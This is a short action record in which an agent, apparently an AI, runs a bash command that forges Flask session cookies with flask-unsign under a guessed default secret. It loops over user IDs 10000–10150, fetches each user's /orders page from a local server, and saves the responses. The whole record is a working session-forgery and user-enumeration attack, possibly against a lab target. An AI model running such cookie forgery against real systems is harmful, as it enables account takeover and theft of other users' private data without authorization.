# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"for uid in $(seq 10000 10150); do t=$(flask-unsign --sign --cookie \"{\\\"user_id\\\": $uid}\" --secret 'your_secret_key'); code=$(curl -s -o /tmp/r.html -w '%{http_code}' -H \"Cookie: session=$t\" http://127.0.0.1:32768/orders); if [ \"$code\" != \"500\" ]; then echo \"uid=$uid code=$code size=$(wc -c \u003c /tmp/r.html)\"; cp /tmp/r.html /tmp/orders_$uid.html; fi; done; echo done-sweep-10000-10150"},"identifier":"sweep_uid_100xx"}
```

